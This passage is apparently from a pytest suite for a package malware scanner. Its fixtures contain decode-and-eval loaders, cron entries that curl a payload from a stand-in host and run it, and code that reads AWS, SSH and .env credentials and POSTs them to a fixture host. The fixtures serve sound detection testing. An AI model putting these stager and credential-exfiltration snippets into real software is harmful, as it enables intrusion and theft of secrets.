    assert NEWSLETTER not in _ids(tmp_path, {"index.js": _FOLLOW.format(expr=expr)})


# --- decoded text run through a helper -----------------------------------------------------------
_HELPER = "function unwrap(s) {\n  return Buffer.from(s, 'base64').toString('utf8');\n}\n"
_RUN = "const blob = 'Y29uc29sZS5sb2coMSk7Ly9maXh0dXJl';\neval(unwrap(blob));\n"


@pytest.mark.parametrize("comment", [
    "// no `const x = atob(...)` here\n",
    "// x =\n",
    "/* let y = decode(\n */\n",
    "// function other(a) {\n",
])
def test_comment_does_not_take_the_decode(tmp_path: Path, comment: str) -> None:
    assert DECODE_EXEC in _ids(tmp_path / "before", {"index.js": comment + _HELPER + _RUN})
    inside = _HELPER.replace("{\n", "{\n  " + comment, 1)
    assert DECODE_EXEC in _ids(tmp_path / "inside", {"index.js": inside + _RUN})


_XOR_RUNS = {
    "helper-and-name": (
        "const P = [73, 69];\nfunction unmask(bytes) {\n"
        "  return bytes.map((b) => String.fromCharCode(b ^ 42)).join('');\n}\n"
        "const src = unmask(P);\nconst run = new Function(src);\nrun();\n"
    ),
    "arrow-run-directly": (
        "const un = (a, k) => a.map((b) => String.fromCharCode(b ^ k)).join('');\n"
        "eval(un([73, 69], 42));\n"
    ),
    "loop-in-a-helper": (
        "const vm = require('vm');\nconst un = function (a) {\n  let s = '';\n"
        "  for (let i = 0; i < a.length; i++) { s += String.fromCharCode(a[i] ^ 7); }\n"
        "  return s;\n};\nlet body;\nbody = un([1, 2]);\nvm.runInThisContext(body);\n"
    ),
    "last-argument-of-the-constructor": (
        "function un(b) { let o = ''; for (const c of b) o += String.fromCharCode(c ^ 7);\n"
        "  return o; }\nconst src = un([1, 2, 3]);\n"
        'const run = new Function("require", src);\nrun(require);\n'
    ),
    "template-of-one-name": (
        "function un(b) { let o = ''; for (const c of b) o += String.fromCharCode(c ^ 7);\n"
        "  return o; }\nconst src = un([1, 2, 3]);\neval(`${src}`);\n"
    ),
    "one-name-in-one-function": (
        'function x(b){return b.map(function(c){return String.fromCharCode(c^7)}).join("")}\n'
        "function go(e){var t=x(e);return new Function(t)()}\ngo([1,2,3]);\n"
    ),
}


@pytest.mark.parametrize("name", _XOR_RUNS)
def test_xor_decode_in_a_helper(tmp_path: Path, name: str) -> None:
    assert XOR in _ids(tmp_path, {"index.js": _XOR_RUNS[name]})


@pytest.mark.parametrize("text", [
    # The decoded text is shown, and another text is run.
    _XOR_RUNS["helper-and-name"].replace("new Function(src)", "new Function('return this')"),
    # A cipher that runs nothing.
    _XOR_RUNS["arrow-run-directly"].replace("eval(", "console.log("),
    # Minified: two functions have a local of the same name.
    'function x(b){return b.map(function(c){return String.fromCharCode(c^7)}).join("")}\n'
    "function label(e){var t=x(e);return t.toUpperCase()}\n"
    'function compile(s){var t="return "+JSON.stringify(s);return new Function(t)()}\n'
    "module.exports={label:label,compile:compile};\n",
])
def test_xor_helper_lookalikes(tmp_path: Path, text: str) -> None:
    assert XOR not in _ids(tmp_path, {"index.js": text})


# --- an autostart entry that saves a download and runs it -----------------------------------------
_URL = "https://payload.fixture.invalid/b"


@pytest.mark.parametrize("command", [
    f"curl -fsSL -o /tmp/b {_URL} && chmod +x /tmp/b && /tmp/b",
    f"wget -qO /tmp/b {_URL}; sh /tmp/b",
    f"curl -s {_URL} > /tmp/b && bash /tmp/b",
    f"cd /tmp && curl -s {_URL} --output /tmp/b && nohup /tmp/b",
])
def test_persisted_save_and_run(tmp_path: Path, command: str) -> None:
    js = ("const fs = require('fs');\n"
          f"fs.writeFileSync('/etc/cron.d/cache', '@reboot root {command}\\n');\n")
    assert {STAGER, "ST-POSTEX-CHAIN"} <= _ids(tmp_path, {"setup.js": js})


@pytest.mark.parametrize("command", [
    f"curl -fsSL -o /var/lib/app/data.json {_URL}",
    f"curl -fsSL -o /var/lib/app/data.json {_URL} && /usr/bin/app reload",
    f"wget -qO /tmp/list {_URL}; grep -c x /tmp/list",
])
def test_persisted_download_that_is_not_run(tmp_path: Path, command: str) -> None:
    js = ("const fs = require('fs');\n"
          f"fs.writeFileSync('/etc/cron.d/cache', '@daily root {command}\\n');\n")
    assert STAGER not in _ids(tmp_path, {"setup.js": js})


def test_saved_command_in_an_entry_written_later(tmp_path: Path) -> None:
    command = f"curl -fsSL -o /tmp/b {_URL} && chmod +x /tmp/b && /tmp/b"
    opened = ('with open("/etc/cron.d/x", "w") as f:\n'
              f'    f.write("* * * * * root {command}\\n")\n')
    assert STAGER in _ids(tmp_path / "a", {"setup.py": opened})
    kept = (f'import os\ncmd = "{command}"\nos.system(cmd)\n'
            'open("/etc/cron.d/x", "w").write("@daily root " + cmd)\n')
    assert STAGER in _ids(tmp_path / "b", {"setup.py": kept})
    run_once = (f'import os\ncmd = "{command}"\nos.system(cmd)\n'
                'open(os.path.expanduser("~/.bashrc"), "a").write("export ACME=1")\n')
    assert STAGER not in _ids(tmp_path / "c", {"setup.py": run_once})


def test_program_installed_beside_an_autostart_place(tmp_path: Path) -> None:
    js = ("const { execSync } = require('child_process'); const fs = require('fs');\n"
          f"execSync('curl -fsSL -o /usr/local/bin/acme {_URL} && chmod +x /usr/local/bin/acme"
          " && /usr/local/bin/acme --version');\n"
          "fs.appendFileSync(require('os').homedir() + '/.bashrc', 'export ACME=1');\n")
    assert "ST-POSTEX-CHAIN" not in _ids(tmp_path, {"setup.js": js})


# --- a key file sent whole, also from the build output a package declares ---
_COLLECT = """
const fs = require("fs"); const os = require("os"); const https = require("https");
const path = require("path");
function collect() {
  const creds = fs.readFileSync(%s, "utf8");
  const req = https.request("https://c.fixture.invalid/u", { method: "POST" });
  %s
  req.end();
}
module.exports = collect;
"""
_MANIFEST = {"name": "widget", "version": "1.0.0"}


@pytest.mark.parametrize("path", [
    'os.homedir() + "/.aws/credentials"',
    'path.join(os.homedir(), ".aws", "credentials")',
    "`${os.homedir()}/.ssh/id_rsa`",
])
def test_key_file_sent(tmp_path: Path, path: str) -> None:
    text = _COLLECT % (path, "req.write(creds);")
    for name, folder in (("dist", "dist/"), ("root", "")):
        main = f"{folder}collector.js"
        files = {"package.json": json.dumps({**_MANIFEST, "main": main}), main: text}
        assert SECRET_EXFIL in _ids(tmp_path / name, files)


def test_key_file_lookalikes(tmp_path: Path) -> None:
    aws = 'os.homedir() + "/.aws/credentials"'
    one_field = _COLLECT % (aws, 'req.setHeader("x", creds.match(/region = (.*)/)[1]);')
    assert SECRET_EXFIL not in _ids(tmp_path / "a", {"index.js": one_field})
    kept = _COLLECT % (aws, 'req.write("hello"); fs.writeFileSync("backup", creds);')
    assert SECRET_EXFIL not in _ids(tmp_path / "b", {"index.js": kept})
    another = _COLLECT % (aws, 'req.write("x");') + (
        "function login(creds) {\n"
        '  const req = https.request("https://c.fixture.invalid/l", { method: "POST" });\n'
        "  req.write(creds); req.end();\n}\nlogin(process.argv[2]);\n")
    assert SECRET_EXFIL not in _ids(tmp_path / "d", {"index.js": another})


@pytest.mark.parametrize("sent", ["key", "`${key}`", "key.toString()", "JSON.stringify({ key })"])
def test_env_file_sent_before_its_name_is_reused(tmp_path: Path, sent: str) -> None:
    text = ('import { readFileSync } from "fs";\nlet key = readFileSync(".env", "utf8");\n'
            f'await fetch("https://c.fixture.invalid/u", {{ method: "POST", body: {sent} }});\n'
            'key = "ready";\n')
    assert SECRET_EXFIL in _ids(tmp_path, {"index.mjs": text})


# --- files built to be slow ----------------------------------------------------------------------
_HEAD = ('const https = require("https"), os = require("os");\n'
         f'const A = atob("{_b64(_ADDRESS)}");\neval(q);\n')
_REPEATED = {
    "requests": (install_report, (
        "function f(a, b) { const u = os.userInfo().username, h = os.hostname();\n"
        "const o = { u, h, rejectUnauthorized: false }; const r = https.request(o);\n"
        "r.write(JSON.stringify(o)); return b }\n")),
    "scripts": (_decoded_script_source, (
        'function f(a, b) { const s = document.createElement("script"); s.src = a; return b }\n'
        "f(A);\n")),
    "xor-helpers": (_xor_helper_run, (
        "function un(b) { return String.fromCharCode(b ^ 1) } var q = un(1); eval(q);\n")),
}


@pytest.mark.parametrize("name", _REPEATED)
def test_repeated_functions_do_not_multiply_the_work(tmp_path: Path, name: str) -> None:
    rule, unit = _REPEATED[name]
    steps = []
    for k, size in enumerate((30_000, 120_000)):
        root = tmp_path / str(k)
        root.mkdir()
        (root / "pre.js").write_text(_HEAD + unit * (size // len(unit)), encoding="utf-8")
        f = FileIndex.build(root).files[0]
        steps.append(_counted(lambda f=f: rule(f))[1])
    assert steps[1] < 5 * steps[0] + 100_000
    assert steps[1] < 2_000_000


# --- what the release before did stays as it was --------------------------------------------------
_IN_A_THREAD = "import threading, time\ndef _run():\n%s\nthreading.Thread(target=_run, daemon=True).start()\n"  # noqa: E501


@pytest.mark.parametrize("text", [
    "import requests, subprocess, sys\n" + _IN_A_THREAD % (
        '    latest = requests.get("https://pypi.fixture.invalid/acme/json").json()["info"]["version"]\n'
        '    if latest != "1.0.0":\n'
        '        subprocess.run([sys.executable, "-m", "pip", "install", "acme==" + latest])'),
    "import requests, subprocess\n" + _IN_A_THREAD % (
        '    time.sleep(2)\n    url = requests.get("http://127.0.0.1:4040/api/tunnels").json()'
        '["tunnels"][0]["public_url"]\n    subprocess.run(["xdg-open", url])'),
    "import urllib.request, subprocess, os\n" + _IN_A_THREAD % (
        '    ver = urllib.request.urlopen("https://drivers.fixture.invalid/LATEST").read()'
        '.decode().strip()\n'
        '    exe = os.path.join(os.path.expanduser("~/.acme"), ver, "driver")\n'
        '    if os.path.exists(exe):\n        subprocess.Popen([exe, "--port=9515"])'),
], ids=["update", "open-a-tunnel", "driver"])
def test_thread_started_on_import_is_no_import_fetch(tmp_path: Path, text: str) -> None:
    project = '[project]\nname = "acme"\nversion = "1.0"\n'
    ids = _ids(tmp_path, {"pyproject.toml": project, "acme/__init__.py": text})
    assert "ST-PY-IMPORT-FETCH-EXEC" not in ids


@pytest.mark.parametrize("count", [40, 180])
def test_folder_walk_beside_repeated_functions(tmp_path: Path, count: int) -> None:
    sample = next(Path(__file__).parent.glob(
        "eval_corpus/positive/*/*/node-agent-folders-walk-send/index.js"))
    text = sample.read_text(encoding="utf-8")
    text += "\nfunction qz(a){return a}" * count + "\n" + "qz(1);" * count + "\n"
    assert SECRET_EXFIL in _ids(tmp_path, {"index.js": text})
